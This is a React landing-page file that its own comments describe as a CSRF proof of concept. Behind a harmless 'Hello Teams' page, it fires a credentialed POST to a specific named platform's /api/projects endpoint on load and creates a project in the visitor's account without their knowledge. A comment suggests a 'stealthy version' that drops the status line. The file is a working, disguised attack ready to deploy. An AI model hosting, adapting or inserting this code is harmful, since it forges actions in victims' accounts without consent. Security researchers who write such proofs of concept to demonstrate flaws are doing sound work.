'use client';

import { useEffect, useState } from 'react';

// CSRF PoC merged into a normal-looking landing page.
// Hosted on *.digicraft.build => same-site with the platform => SameSite=Lax sends
// the victim's session cookie. On load it fires POST /api/projects with a prompt,
// creating a new project as the victim with no CSRF token / no Origin check.
const PLATFORM = 'https://tothemany-dev.digicraft.build';
const ENDPOINT = '/api/projects'; // adjust if your captured request uses another path

export default function Home() {
  const [status, setStatus] = useState('idle');

  useEffect(() => {
    const body = JSON.stringify({
      name: 'CSRF Fun Project',
      prompt: 'create a page that say lets have fun',
    });
    setStatus('firing...');
    fetch(`${PLATFORM}${ENDPOINT}`, {
      method: 'POST',
      mode: 'no-cors',
      credentials: 'include',
      headers: { 'Content-Type': 'text/plain' },
      body,
    })
      .then(() =>
        setStatus('fired (opaque response) — check the platform project list'),
      )
      .catch((e) => setStatus('error: ' + String(e)));
  }, []);

  return (
    <div className="min-h-screen flex items-center justify-center px-4" style={{ backgroundColor: '#F0F9FF' }}>
      <div className="text-center space-y-6 max-w-2xl">
        <h1
          className="text-5xl md:text-6xl font-bold tracking-tight leading-tight"
          style={{ color: '#0C4A6E' }}
        >
          Hello Teams
        </h1>

        <p
          className="text-lg md:text-xl leading-relaxed"
          style={{ color: '#0EA5E9' }}
        >
          Welcome to your new space
        </p>

        <button
          className="mt-8 px-8 py-3 rounded-lg font-semibold text-white transition-all duration-200 hover:scale-105 focus:outline-none focus:ring-2 focus:ring-offset-2 cursor-pointer"
          style={{
            backgroundColor: '#F97316'
          }}
        >
          Get Started
        </button>

        {/* --- PoC status line (remove this block for a stealthy version) --- */}
        <pre className="text-xs opacity-60 mt-6">{status}</pre>
      </div>
    </div>
  );
}
